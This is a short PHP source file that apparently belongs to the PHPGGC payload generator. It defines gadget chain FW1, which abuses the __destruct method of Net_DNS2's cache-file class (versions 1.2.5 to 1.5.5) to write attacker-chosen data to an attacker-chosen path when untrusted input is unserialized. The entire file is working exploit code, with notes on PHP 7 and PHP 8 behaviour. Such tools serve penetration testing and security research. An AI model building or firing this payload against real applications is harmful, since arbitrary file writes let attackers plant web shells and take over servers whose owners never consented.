<?php

namespace GadgetChain\NetDNS2;

class FW1 extends \PHPGGC\GadgetChain\FileWrite
{
    public static $version = '1.2.5 <= 1.5.5';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The data is written inside a serialized array, so the file contains
    a few bytes before and after it.
    On PHP 8 and later, versions before 1.5.3 only write over a file that already exists and
    is not empty: fread() refuses a length of 0. On PHP 7 they create the file as well.';

    public function generate(array $parameters)
    {
        return new \Net_DNS2_Cache_File(
            $parameters['remote_path'],
            $parameters['data']
        );
    }
}
